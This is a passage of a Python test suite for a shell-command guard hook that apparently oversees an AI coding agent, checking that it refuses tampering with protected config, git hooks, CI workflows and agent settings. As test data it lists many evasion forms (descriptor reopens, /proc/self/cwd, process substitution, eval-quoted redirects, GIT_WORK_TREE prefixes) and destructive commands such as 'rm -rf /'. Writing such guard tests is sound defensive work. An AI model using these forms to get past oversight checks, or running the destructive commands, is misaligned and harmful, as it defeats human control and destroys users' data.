        for cmd in self.DEV_PREFIX_AIOPS + ("sed --in s/a/b/ .aiops/config.json",):
            check(cmd, self.root, "G-ART-05")


    def test_round14_fixes(self):
        """0026 S39 (review round 14): R14-1 (a descriptor device written after a read redirect reopens its file; a
        path through a descriptor is refused), R14-2 (`export GIT_WORK_TREE=…` applies to later git commands), R14-3
        (gawk `--include inplace`). The guard is only asked for its decision: nothing is run."""
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        (home / "bin" / "tool").write_text("a\n")
        self.env = {**self.env, "HOME": str(home)}

        def check(cmd, session, rule, *words):
            with self.subTest(cmd=cmd, session=session.name):
                r = self.engine(cmd, session)
                if rule is None:
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
                    return
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rule}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)
                for w in words:
                    self.assertIn(w, r.stderr, cmd)

        for session in (self.root, self.plain):
            for d in ("out", "src"):
                (session / d).mkdir(exist_ok=True)
            (session / "in.txt").write_text("b\na\n")
            for cmd in self.FD_REOPEN:
                check(cmd, session, "G-FAIL-05", "reopens")
            for cmd in self.FD_PATH:
                check(cmd, session, "G-FAIL-05", "descriptors")
            for cmd in self.GIT_EXPORT_BIN + self.GAWK_INCLUDE_BIN:
                check(cmd, session, "G-TOOL-04")
            for cmd in self.GIT_EXPORT_LINK + ("ln -s out q && gawk --incl=inplace 1 in.txt",):
                check(cmd, session, "G-FAIL-05", "makes a symlink")
            for cmd in self.FD_ALLOWED + self.GIT_EXPORT_ALLOWED + self.GAWK_ALLOWED:
                check(cmd, session, None)
        check("echo evil < .aiops/config.json > /dev/stdin", self.root, "G-FAIL-05", "reopens")
        check("exec 3< .aiops; echo x > /dev/fd/3/config.json", self.root, "G-FAIL-05", "descriptors")
        check("export GIT_WORK_TREE=.aiops && git checkout HEAD -- config.json", self.root, "G-ART-05")
        check("gawk --include inplace 1 .aiops/config.json", self.root, "G-ART-05")


    def test_round15_fixes(self):
        """0026 S40 (review round 15): R15-1 (a descriptor or /proc target is read as written, joined to the cwd and
        folded; only the canonical devices are exempt), R15-2 (gawk in-place, the symlink rule's reading restored),
        R15-4, undone by S41 (R16-1): any `<` token counts, so `LT_REFUSED` is G-FAIL-05. The guard is only asked."""
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        (home / "bin" / "tool").write_text("a\n")
        self.env = {**self.env, "HOME": str(home)}

        def check(cmd, session, rule, *words):
            with self.subTest(cmd=cmd, session=session.name):
                r = self.engine(cmd, session)
                if rule is None:
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
                    return
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rule}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)
                for w in words:
                    self.assertIn(w, r.stderr, cmd)

        for session in (self.root, self.plain):
            (session / "out").mkdir(exist_ok=True)
            (session / "in.txt").write_text("b\na\n")
            for cmd in self.FD_SPELLED:
                check(cmd, session, "G-FAIL-05")
            for cmd in self.GAWK_R15_LINK:
                check(cmd, session, "G-FAIL-05", "makes a symlink")
            for cmd in self.GAWK_R15_BIN:
                check(cmd, session, "G-TOOL-04")
            for cmd in self.LT_ALLOWED + self.FD_ALLOWED:
                check(cmd, session, None)
            for cmd in self.LT_REFUSED:  # 0026 S41: any `<` counts again
                check(cmd, session, "G-FAIL-05", "reopens")
        check("echo evil < .aiops/config.json > /dev//stdin", self.root, "G-FAIL-05")

    def test_round16_fixes(self):
        """0026 S41 (review round 16, R16-1): every `<` or `<>` token counts again, so a real `<` that S40's
        `[[ ]]`/`(( ))`/comment filter hid makes a descriptor-device write G-FAIL-05. The guard is only asked."""
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        (home / "bin" / "tool").write_text("a\n")
        self.env = {**self.env, "HOME": str(home)}

        def blocked(cmd, session):
            with self.subTest(cmd=cmd, session=session.name):
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn("[G-FAIL-05]", r.stderr, cmd)
                self.assertIn("reopens", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)

        for session in (self.root, self.plain):
            for cmd in self.LT_HIDDEN:
                blocked(cmd, session)
        blocked("cat [[ < .aiops/config.json ]] > /dev/stdin", self.root)

    # 0026 S43 (review round 18, R18-1): (quoted form, its unquoted control); the quoted operator word hid the real
    # redirect's target, so the quoted form must get the control's rule
    QUOTED_OP_BOTH = (
        ("echo '>' > ~/bin/tool", "echo x > ~/bin/tool"),
        ("echo \\> > ~/bin/tool", "echo x > ~/bin/tool"),
        ("echo '<>' > ~/bin/tool", "echo x > ~/bin/tool"),
        ("echo '>&' > ~/bin/tool", "echo x > ~/bin/tool"),
        ("cat in.txt '>' > ~/bin/tool", "cat in.txt > ~/bin/tool"),
        ("bash -c \"echo '>' > ~/bin/tool\"", "bash -c \"echo x > ~/bin/tool\""),
        ("echo '>' > /proc/self/cwd/x", "echo x > /proc/self/cwd/x"),
        ("exec 3< ~/bin/tool; echo '>' > /dev/fd/3", "exec 3< ~/bin/tool; echo x > /dev/fd/3"),
    )
    QUOTED_OP_GATED = (  # the initialized repo in state 4 (the lock is off)
        ("echo '>' > .aiops/config.json", "echo x > .aiops/config.json"),
        ("echo '>>' >> .aiops/config.json", "echo x >> .aiops/config.json"),
        ("echo '>|' >| .aiops/config.json", "echo x >| .aiops/config.json"),
        ("echo '&>' &> .aiops/config.json", "echo x &> .aiops/config.json"),
        ("echo '>' > .git/hooks/pre-commit", "echo x > .git/hooks/pre-commit"),
        ("echo '>' > .claude/settings.json", "echo x > .claude/settings.json"),
    )
    QUOTED_LT = (  # R18-2 (S43), refused again by S44: the plain reading keeps a quoted `<` as a `<` token
        "echo '<' > /dev/stdout",
        'echo "<" > /dev/stderr',
        "echo \\< > /dev/stderr",
        "grep -c '<' in.txt > /dev/stderr",
        "echo '<>' > /dev/stdout",
        "echo '<>'; echo x > /dev/stdout",
    )

    def table_0027(self, refused, allowed):
        """0027 (spec AC-1 to AC-4): each refused row gets its control's rule id with a procedure, in the repos the row
        names ("both": the plain repo and the initialized one, state 4; "init": the initialized one); each allowed
        row exits 0 there. A fake HOME holds bin/tool. The guard is only asked."""
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        (home / "bin" / "tool").write_text("a\n")
        self.env = {**self.env, "HOME": str(home)}
        repos = {"both": (self.root, self.plain), "init": (self.root,)}
        for cmd, where, control in refused:
            for session in repos[where]:
                with self.subTest(cmd=cmd, session=session.name):
                    c = self.engine(control, session)
                    self.assertEqual(c.returncode, 2, f"control {control}: {c.stderr}")
                    rid = re.search(r"\[(G-[A-Z]+-\d+)\]", c.stderr).group(1)
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                    self.assertIn(f"[{rid}]", r.stderr, cmd)
                    self.assertIn("Procedure:", r.stderr, cmd)
        for cmd, where in allowed:
            for session in repos[where]:
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")

    def test_0027_find_exec(self):
        """0027 S1 (spec R-1, AC-1): the command find runs with -exec, -execdir, -ok or -okdir is judged like that
        command run on its own, not only when it is a shell."""
        self.table_0027(
            (
                (r"find out -maxdepth 0 -exec cp evil ~/bin/tool \;", "both", "cp evil ~/bin/tool"),
                (r"find out -maxdepth 0 -execdir cp evil ~/bin/tool \;", "both", "cp evil ~/bin/tool"),
                (
                    r"find out -maxdepth 0 -exec rm -rf .aiops/0001-csv-export \;",
                    "init",
                    "rm -rf .aiops/0001-csv-export",
                ),
                (r"find out -maxdepth 0 -ok tee ~/bin/tool \;", "both", "tee ~/bin/tool"),
            ),
            (
                ("find . -name '*.pyc' -exec rm {} +", "both"),
                ("find src -type f -exec grep -l x {} +", "both"),  # `find .` is G-ART-04 on main (.aiops is under it)
            ),
        )

    def test_0027_process_substitution(self):
        """0027 S2 (spec R-2, AC-2): the command inside <(…) or >(…) is judged like that command run on its own."""
        self.table_0027(
            (
                ("cat <(cp evil ~/bin/tool)", "both", "cp evil ~/bin/tool"),
                ("cat <(rm -rf .aiops/0001-csv-export)", "init", "rm -rf .aiops/0001-csv-export"),
                ("tee >(cp evil ~/bin/tool) < in.txt", "both", "cp evil ~/bin/tool"),
                ("diff <(echo a) <(echo x > ~/bin/tool)", "both", "echo x > ~/bin/tool"),
                # 0027 S6 (review round 1, R1-1): a substitution that is a redirect's target
                ("echo x > >(rm -rf .aiops/0001-csv-export)", "init", "rm -rf .aiops/0001-csv-export"),
                ("make 2> >(tee ~/bin/tool >&2)", "both", "tee ~/bin/tool"),
                ("echo x >> >(cp evil ~/bin/tool)", "both", "cp evil ~/bin/tool"),
            ),
            (
                ("exec > >(tee -a build.log) 2>&1", "both"),
                ("diff <(ls) <(ls -a)", "both"),
                ("paste <(cut -f1 in.txt) <(cut -f2 in.txt)", "both"),
            ),
        )

    def test_0027_git_directories(self):
        """0027 S3 (spec R-3, AC-3): GIT_WORK_TREE=<dir> on a git command is also read as `git -C <dir> …`;
        GIT_INDEX_FILE=<path> and a prefix GIT_DIR=<dir> are write targets (every GIT_DIR= prefix, as S39's export).
        S6 (review round 1, R1-2 to R1-4): read from the command's prefix, wrappers included, and nowhere else; a
        relative GIT_INDEX_FILE also from the repo top, where git resolves it."""
        rel_home = f"../{self.root.name}.home/bin/tool"  # the fake HOME's tool, from the repo top
        self.table_0027(
            (
                (
                    "GIT_WORK_TREE=.claude git checkout HEAD -- settings.json",
                    "init",
                    "git checkout HEAD -- .claude/settings.json",
                ),
                (  # `GIT_WORK_TREE=.aiops …` is already G-ART-05 on main (.aiops/ is a target); a protected path instead
                    "GIT_WORK_TREE=.github git rm --cached workflows/aiops-gates.yml",
                    "init",
                    "git rm --cached .github/workflows/aiops-gates.yml",
                ),
                ("GIT_INDEX_FILE=$HOME/bin/tool git add in.txt", "both", "echo x > ~/bin/tool"),
                ("GIT_DIR=$HOME/bin git init", "both", "echo x > ~/bin/tool"),
                (
                    "env GIT_WORK_TREE=.claude git checkout HEAD -- settings.json",
                    "init",
                    "git checkout HEAD -- .claude/settings.json",
                ),
                (f"cd src && GIT_INDEX_FILE={rel_home} git add app.py", "init", "echo x > ~/bin/tool"),
            ),
            (
                ("GIT_INDEX_FILE=/tmp/0027.idx git add in.txt", "init"),
                ("GIT_WORK_TREE=src git status", "init"),
                ("grep -rn GIT_DIR= src", "both"),
                ("git log --grep GIT_DIR=.git", "init"),
            ),
        )

    def test_0027_proc_self_cwd(self):
        """0027 S4 (spec R-4, AC-4): git porcelain paths under /proc/self/cwd are judged against the shell's cwd, by
        a second text of the command with the word-initial /proc/self/cwd read as `.`."""
        self.table_0027(
            (
                ("cd .aiops && git -C /proc/self/cwd rm config.json", "init", "git rm .aiops/config.json"),
                (
                    "cd .aiops && git -C /proc/self/cwd checkout HEAD -- config.json",
                    "init",
                    "git checkout HEAD -- .aiops/config.json",
                ),
                ("cd .aiops && cd /proc/self/cwd && git rm config.json", "init", "git rm .aiops/config.json"),
                ("cd .aiops && pushd /proc/self/cwd && git rm config.json", "init", "git rm .aiops/config.json"),
            ),
            (
                ("git -C /proc/self/cwd status", "both"),
                ("cd src && git -C /proc/self/cwd add a.py", "init"),
                ("cd /tmp && git -C /proc/self/cwd status", "both"),  # S6: the two readings' cwds differ
            ),
        )

    def test_round18_fixes(self):
        """0026 S43 (review round 18, R18-1, R18-2): a quoted or escaped operator character is a word, never an
        operator, so the real redirect after `'>'` is judged as the unquoted form is. The guard is only asked."""
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        (home / "bin" / "tool").write_text("a\n")
        self.env = {**self.env, "HOME": str(home)}

        def same_rule(cmd, control, session):
            with self.subTest(cmd=cmd, session=session.name):
                c = self.engine(control, session)
                self.assertEqual(c.returncode, 2, f"control {control}: {c.stderr}")
                rid = re.search(r"\[(G-[A-Z]+-\d+)\]", c.stderr).group(1)
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rid}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)

        for session in (self.root, self.plain):
            for cmd, control in self.QUOTED_OP_BOTH:
                same_rule(cmd, control, session)
            for cmd in self.QUOTED_LT:  # 0026 S44: G-FAIL-05 again, as at 6e80aa5 (the CHANGELOG's trade-off)
                with self.subTest(cmd=cmd, session=session.name):
                    r = self.engine(cmd, session)
                    self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                    self.assertIn("[G-FAIL-05]", r.stderr, cmd)
        for cmd, control in self.QUOTED_OP_GATED:
            same_rule(cmd, control, self.root)

    # 0026 S44 (review round 19): (form, its unquoted control); each was refused at 6e80aa5 with the control's rule
    R19_1_BOTH = (
        ('echo "$(echo ")")"; echo x > ~/bin/tool', "echo x > ~/bin/tool"),
        ('echo "$(sed "s/)//" in.txt)"; echo x > ~/bin/tool', "echo x > ~/bin/tool"),
        ('echo "$(echo "a)")"; echo x > ~/bin/tool', "echo x > ~/bin/tool"),
        ('x="$(printf "%s)" a)"; echo x > ~/bin/tool', "echo x > ~/bin/tool"),
        ('echo "$(echo ")")" > ~/bin/tool', "echo x > ~/bin/tool"),
        ('echo "$(echo "x" ")")" > ~/bin/tool', "echo x > ~/bin/tool"),
        ('git commit -m "$(printf "fix: smile :)")" && echo x > ~/bin/tool', "echo x > ~/bin/tool"),
        ('echo "$(echo ")")"; cp in.txt ~/bin/tool', "cp in.txt ~/bin/tool"),
        ('echo "$(echo "$(echo ")")")"; echo x > ~/bin/tool', "echo x > ~/bin/tool"),
        (
            'echo "$(echo ")")"; exec 3< ~/bin/tool; echo x > /dev/fd/3',
            "exec 3< ~/bin/tool; echo x > /dev/fd/3",
        ),
    )
    R19_1_GATED = (
        ('echo "$(echo ")")"; echo x > .aiops/config.json', "echo x > .aiops/config.json"),
        ('echo "$(echo ")")" && rm -rf .aiops/0001-csv-export', "rm -rf .aiops/0001-csv-export"),
        ('echo "$(echo ")")"; git checkout HEAD -- .aiops/config.json', "git checkout HEAD -- .aiops/config.json"),
    )
    R19_2_BOTH = (
        ("eval true ';' echo x '>' ~/bin/tool", "echo x > ~/bin/tool"),
        ("watch -n1 true ';' echo x '>' ~/bin/tool", "echo x > ~/bin/tool"),
        ("eval echo x '>' ~/bin/tool", "echo x > ~/bin/tool"),
        ('eval "echo x" ">" ~/bin/tool', "echo x > ~/bin/tool"),
        ("parallel echo x '>' ~/bin/tool ::: a", "echo x > ~/bin/tool"),
        ("eval echo x '>' /proc/self/cwd/x", "echo x > /proc/self/cwd/x"),
    )
    R19_2_GATED = (("eval 'echo x' '>' .aiops/config.json", "echo x > .aiops/config.json"),)

    def test_round19_fixes(self):
        """0026 S44 (review round 19, R19-1, R19-2): the plain reading follows the marked one, so a form after a
        `"$(…)"` with a nested `)`, and a quoted operator in a word `eval`, `watch` or `parallel` joins, get the rule
        their unquoted control gets. S43's quoted forms stay refused. The guard is only asked."""
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        (home / "bin").mkdir(parents=True)
        (home / "bin" / "tool").write_text("a\n")
        self.env = {**self.env, "HOME": str(home)}

        def same_rule(cmd, control, session):
            with self.subTest(cmd=cmd, session=session.name):
                c = self.engine(control, session)
                self.assertEqual(c.returncode, 2, f"control {control}: {c.stderr}")
                rid = re.search(r"\[(G-[A-Z]+-\d+)\]", c.stderr).group(1)
                r = self.engine(cmd, session)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rid}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)

        for session in (self.root, self.plain):
            for cmd, control in self.R19_1_BOTH + self.R19_2_BOTH + self.QUOTED_OP_BOTH:
                same_rule(cmd, control, session)
        for cmd, control in self.R19_1_GATED + self.R19_2_GATED + self.QUOTED_OP_GATED:
            same_rule(cmd, control, self.root)
        # the CHANGELOG's trade-offs: refused again through the plain reading, as at 6e80aa5 (none writes in bash)
        for session in (self.root, self.plain):
            for cmd in ("echo x \\| tee ~/bin/tool", "trap 'echo x' '>' ~/bin/tool", "bash -c 'echo x' '>' ~/bin/tool"):
                same_rule(cmd, "echo x > ~/bin/tool", session)


class ProtectedTree(RepoCase):
    """0005 S5 (gap 1): deleting or moving a directory that holds the repo, .aiops/.git, a protected path or a
    tracked secret is blocked in every state; ordinary deletes stay allowed."""

    def setUp(self):
        super().setUp()
        self.to_execution()  # state 4: the read-only lock is off
        for rel in (".github/workflows/aiops-gates.yml", ".claude/settings.json", "docs/CODEOWNERS", "build/out.o"):
            (self.root / rel).parent.mkdir(parents=True, exist_ok=True)
            (self.root / rel).write_text("x\n")
        (self.root / ".aiops" / "config" / "protected-paths").write_text("docs/CODEOWNERS ownership is human-owned\n")

    def bash(self, cmd):
        return self.hook("pre-bash", self.hook_input("Bash", command=cmd), env={"CLAUDE_PROJECT_DIR": str(self.root)})

    def test_blocks_in_unlocked_state(self):
        for cmd in (
            "rm -rf ./",
            "rm -rf -- .",
            'rm -rf "$PWD"',
            f"rm -rf {self.root}",
            "rm -rf ..",
            "rm -rf ~/",
            "rm -rf /",
            "rm -rf .github/workflows",
            "mv .github /tmp/x",
            "rm -rf .claude",
            "rm -rf .aiops",
            "rm -rf .git",
            "rm -rf docs",
            "rmdir .github",
            "find .github -delete",
            "find . -delete",
        ):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 2, cmd)
            want = "G-ART-05" if ".aiops" in cmd else "G-TOOL-03" if ".git " in cmd + " " else "G-FILE-05"
            self.assertIn(f"[{want}]", r.stderr, cmd)  # AC-1: the exact id (review round 1)
            self.assertIn("Procedure:", r.stderr, cmd)

    def test_allows_ordinary_deletes(self):
        import time

        nm = self.root / "node_modules"
        for i in range(100):
            d = nm / f"p{i}"
            d.mkdir(parents=True)
            for j in range(100):
                (d / f"f{j}.js").write_text("")
        for cmd in (
            "rm -rf build/",
            "rm src/app.py",
            "cp README.md docs/",
            "mv src/app.py src/b.py",
            "find . -name '*.pyc' -delete",
            "find build -type f -delete",
        ):
            r = self.bash(cmd)
            self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")
        t = time.monotonic()
        r = self.bash("rm -rf node_modules")
        took = time.monotonic() - t
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertLess(took, 2.0, "the hook itself starts python; the tree check must not walk node_modules")
        from sdlc_engine import guards

        t = time.monotonic()
        self.assertIsNone(guards._contains_protected(self.root, "node_modules", self.root))
        self.assertLess(time.monotonic() - t, 0.2)

    def test_tracked_secret_dir(self):
        (self.root / "config").mkdir()
        (self.root / "config" / "prod.key").write_text("k\n")
        git(self.root, "add", "-f", "config/prod.key")
        git(self.root, "commit", "-qm", "key")
        r = self.bash("rm -rf config")
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertIn("[G-FILE-05]", r.stderr)


class ListingBound(ProtectedTree):
    """0025 S4 (R-1, AC-1, AC-4): the protected-file listings (`_protected_files_under`, the `.aiops` walk of a
    filtered `find`) walk at most 65,536 entries within the call's 5 s, and `_contains_protected`'s `git ls-files`
    runs once per segment under that deadline: a timeout blocks instead of reading "nothing tracked". The listing
    and the messages equal 0.4.0's (`tests/protected_oracle.py`)."""

    test_blocks_in_unlocked_state = test_allows_ordinary_deletes = test_tracked_secret_dir = None  # run there

    def bash_said(self, cmd):
        from sdlc_engine import guards

        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        return guards.check_bash(self.hook_input("Bash", command=cmd)) or ""

    def test_equals_the_old_listing(self):
        from protected_oracle import old_protected_files_under

        from sdlc_engine import guards

        junk = self.root / ".git" / "zz-junk"
        for i in range(30):
            (junk / f"d{i:02}").mkdir(parents=True)
            for j in range(100):
                (junk / f"d{i:02}" / f"f{j:02}").write_text("")
        (self.root / ".aiops" / "config" / "protected-paths").write_text(
            "docs/CODEOWNERS ownership is human-owned\ngovernance/* org policy\na/**/b deep\nx/*/y* nested\n"
            "*.lock lockfiles\n**/b any depth\n**/secrets.yaml secrets at any depth\n"
        )  # 0025 S11: `**/` with no literal prefix (review round 1)
        for rel in (
            "governance/p.md", "governance/.hidden", "governance/sub/q.md", "a/b", "a/c/b", "a/c/d/b", "x/m/y1",
            "x/m/n/y2", "x/.h/y3", "z.lock", "sub/q.lock", "docs/.env", "docs/k.pem", "docs/.env.example",
            "secrets.yaml", "deploy/secrets.yaml", "deploy/prod/secrets.yaml", "deploy/prod/eu/secrets.yaml",
            ".hid/secrets.yaml",
        ):  # fmt: skip
            (self.root / rel).parent.mkdir(parents=True, exist_ok=True)
            (self.root / rel).write_text("x\n")
        (self.root / "governance" / "link").symlink_to(self.root / "a", target_is_directory=True)
        locked = self.root / "governance" / "locked"
        locked.mkdir()
        (locked / "in.md").write_text("x\n")
        git(self.root, "add", "-f", "docs/.env", "docs/k.pem", "docs/.env.example", "z.lock", "a/c/b")
        git(self.root, "commit", "-qm", "fixture")
        locked.chmod(0)
        try:  # restored here: tearDown removes the tree before any cleanup would run
            for rel in ("", ".", ".github", "docs", "zz", "governance", "a", "x"):
                with self.subTest(rel=rel):
                    self.assertEqual(
                        guards._protected_files_under(self.root, rel), old_protected_files_under(self.root, rel)
                    )
        finally:
            locked.chmod(0o755)
        self.assertIn(".git/zz-junk/d00/f00", guards._protected_files_under(self.root, ""))  # the walk reaches it

    def test_listing_cap(self):
        from unittest import mock

        from sdlc_engine import secret_scan

        objects = self.root / ".git" / "objects" / "zz"
        objects.mkdir(parents=True, exist_ok=True)
        for i in range(600):
            (objects / f"o{i:03}").write_text("")
        self.assertEqual(self.bash_said("find . -name '*.pyc' -delete"), "")
        with mock.patch.object(secret_scan, "LIST_ENTRIES", 500):
            said = self.bash_said("find . -name '*.pyc' -delete")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("'.git/*'", said)
        self.assertIn("directory entries", said)

    def test_listing_cap_aiops(self):
        from unittest import mock

        from sdlc_engine import secret_scan

        many = self.root / ".aiops" / "0001-csv-export" / "notes"
        many.mkdir()
        for i in range(600):
            (many / f"n{i:03}.txt").write_text("")
        self.assertEqual(self.bash_said("find build -name '*.o' -delete"), "")
        with mock.patch.object(secret_scan, "LIST_ENTRIES", 500):
            said = self.bash_said("find . -name '*.o' -delete")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("directory entries", said)

    def test_find_protected_tests_cap(self):
        """0025 S16 (review round 3, HIGH): G-FILE-05's filtered `find` meets every test against every protected file
        (all of `.git`); more than 1,024 tests block before any listing."""


        tests = " ".join(["-path a"] * 1025)
        with patch_guards("_protected_files_under", side_effect=AssertionError("listed")):
            said = self.bash_said(f"find . {tests} -delete")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("1,024 find tests", said)

    def test_find_protected_reads_the_deadline(self):
        """0025 S16: `_find_hits_protected` reads the deadline per file; `_find_hits_aiops` is never reached."""

        from helpers import LockWork
        from sdlc_engine import guards

        real = guards._fnmatch

        calls = []

        def slow(*a, **kw):
            calls.append(1)
            now[0] += 0.1
            return real(*a, **kw)

        now, stack = LockWork.fake_clock()
        tests = " ".join(f"-iname x{i}" for i in range(60))
        aiops = patch_guards("_find_hits_aiops", side_effect=AssertionError("reached .aiops"))
        with stack, aiops, patch_guards("_fnmatch", slow):
            said = self.bash_said(f"find . {tests} -delete")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("after 5 s", said)
        self.assertLessEqual(len(calls), 50 + 2 * 60, "the file loop ran past the deadline")  # one file's tests late

    def test_one_git_lookup_per_segment(self):
        import subprocess
        from unittest import mock

        from protected_oracle import old_contains_protected

        build = self.root / "build"
        for i in range(300):
            (build / f"d{i:03}").mkdir(parents=True, exist_ok=True)
            (build / f"d{i:03}" / "o.txt").write_text("x\n")
        (build / "d150" / ".env").write_text("S=1\n")
        git(self.root, "add", "-f", "build")
        git(self.root, "commit", "-qm", "build")
        real, calls = subprocess.run, []

        def counted(args, *a, **kw):
            if "ls-files" in list(args):
                calls.append(args)
            return real(args, *a, **kw)

        with mock.patch("subprocess.run", counted):
            said = self.bash_said("rm -rf build/*")
        self.assertEqual(len(calls), 1, [c[-3:] for c in calls[:5]])
        targets = sorted(str(p.relative_to(self.root)) for p in build.iterdir())
        want = next(r for r in (old_contains_protected(self.root, t, self.root) for t in targets) if r)
        self.assertIn("[G-FILE-05]", said)
        self.assertIn(want, said)

    def test_git_timeout_blocks(self):
        import subprocess
        from unittest import mock

        (self.root / "conf").mkdir()
        (self.root / "conf" / ".env").write_text("S=1\n")
        git(self.root, "add", "-f", "conf/.env")
        git(self.root, "commit", "-qm", "conf")
        self.assertIn("[G-FILE-05]", self.bash_said("rm -rf conf"))
        real = subprocess.run

        def timing_out(args, *a, **kw):
            if "ls-files" in list(args):
                raise subprocess.TimeoutExpired(args, kw.get("timeout") or 0)
            return real(args, *a, **kw)

        with mock.patch("subprocess.run", timing_out):
            said = self.bash_said("rm -rf conf")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("'conf'", said)
        self.assertIn("5 s", said)

        def failing(args, *a, **kw):
            if "ls-files" in list(args):
                return subprocess.CompletedProcess(args, 128, "", "fatal: not a git repository")
            return real(args, *a, **kw)

        with mock.patch("subprocess.run", failing):  # 0025 S11: a failed lookup in a git repo blocks
            said = self.bash_said("rm -rf conf")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("'conf'", said)

    def test_lookup_error_blocks(self):  # 0025 S11 (review round 1): E2BIG read as "nothing tracked" was a fail-open
        import errno
        import subprocess
        import tempfile
        from unittest import mock

        from sdlc_engine import guards

        (self.root / "conf").mkdir()
        (self.root / "conf" / ".env").write_text("S=1\n")
        (self.root / "build").mkdir(exist_ok=True)
        git(self.root, "add", "-f", "conf/.env")
        git(self.root, "commit", "-qm", "conf")
        real = subprocess.run

        def too_long(args, *a, **kw):
            if "ls-files" in list(args):
                raise OSError(errno.E2BIG, "Argument list too long")
            return real(args, *a, **kw)

        for cmd, word in (("rm -rf conf", "'conf'"), ("rm -rf build conf", "'build'")):
            with self.subTest(cmd=cmd), mock.patch("subprocess.run", too_long):
                said = self.bash_said(cmd)
                self.assertIn("[G-FAIL-03]", said)
                self.assertIn(word, said)
                self.assertIn("a failed git lookup", said)
        with tempfile.TemporaryDirectory() as plain:  # not a git repo: nothing tracked, 0.4.0's meaning
            self.assertIsNone(guards._git_bounded(plain, "ls-files", "-z", "--", ".", word=".", strict=True))

    def test_lookup_chunks_by_bytes(self):
        import subprocess
        from unittest import mock

        from protected_oracle import old_contains_protected
        from sdlc_engine import guards

        base = self.root / "build" / ("p" * 250) / ("q" * 250) / ("r" * 250)
        for i in range(300):
            (base / f"{'s' * 200}{i:03}").mkdir(parents=True)
            (base / f"{'s' * 200}{i:03}" / "o.txt").write_text("x\n")
        (base / f"{'s' * 200}150" / ".env").write_text("S=1\n")
        git(self.root, "add", "-f", "build")
        git(self.root, "commit", "-qm", "build")
        real, calls = subprocess.run, []

        def counted(args, *a, **kw):
            if "ls-files" in list(args):
                calls.append(args)
            return real(args, *a, **kw)

        rel = base.relative_to(self.root)
        with mock.patch("subprocess.run", counted):
            said = self.bash_said(f"rm -rf {rel}/s*")
        self.assertGreater(len(calls), 1)
        for c in calls:
            self.assertLessEqual(sum(len(a.encode()) + 1 for a in c), guards.LS_FILES_BYTES + 200, c[:4])
        targets = sorted(str(p.relative_to(self.root)) for p in base.iterdir())
        want = next(r for r in (old_contains_protected(self.root, t, self.root) for t in targets) if r)
        self.assertIn("[G-FILE-05]", said)
        self.assertIn(want, said)

    def test_prefixless_double_star_untracked(self):
        (self.root / ".aiops" / "config" / "protected-paths").write_text("**/secrets.yaml secrets at any depth\n")
        (self.root / "deploy" / "prod").mkdir(parents=True)
        (self.root / "deploy" / "prod" / "secrets.yaml").write_text("k: v\n")
        said = self.bash_said("find . -name secrets.yaml -delete")
        self.assertIn("[G-FILE-05]", said)
        self.assertIn("deploy/prod/secrets.yaml", said)

    def test_delete_inside_a_submodule(self):
        """0025 S14 (review round 2): a strict `ls-files` blocks on a non-zero exit, so a pathspec git rejects inside a
        submodule would turn a delete 0.4.0 allowed into G-FAIL-03. The submodule is a gitlink to a nested repo (no
        clone, no protocol override); the deletes inside it and of it are decided as 0.4.0 decides them."""
        from protected_oracle import old_contains_protected

        sub = self.root / "vendor" / "sub"
        sub.mkdir(parents=True)
        git(sub, "init", "-q")
        (sub / "keep.txt").write_text("x\n")
        git(sub, "add", "keep.txt")
        git(sub, "-c", "user.name=t", "-c", "user.email=t@x", "commit", "-qm", "sub")
        git(self.root, "update-index", "--add", "--cacheinfo", f"160000,{git(sub, 'rev-parse', 'HEAD')},vendor/sub")
        git(self.root, "commit", "-qm", "submodule")
        (sub / "build").mkdir()
        for target in ("vendor/sub/build", "vendor/sub"):
            with self.subTest(target=target):
                said = self.bash_said(f"rm -rf {target}")
                old = old_contains_protected(self.root, target, self.root)
                if old:
                    self.assertIn("[G-FILE-05]", said)
                else:
                    self.assertEqual(said, "")  # 0.4.0 allowed it: no "failed git lookup"


class EverydayCommands(RepoCase):
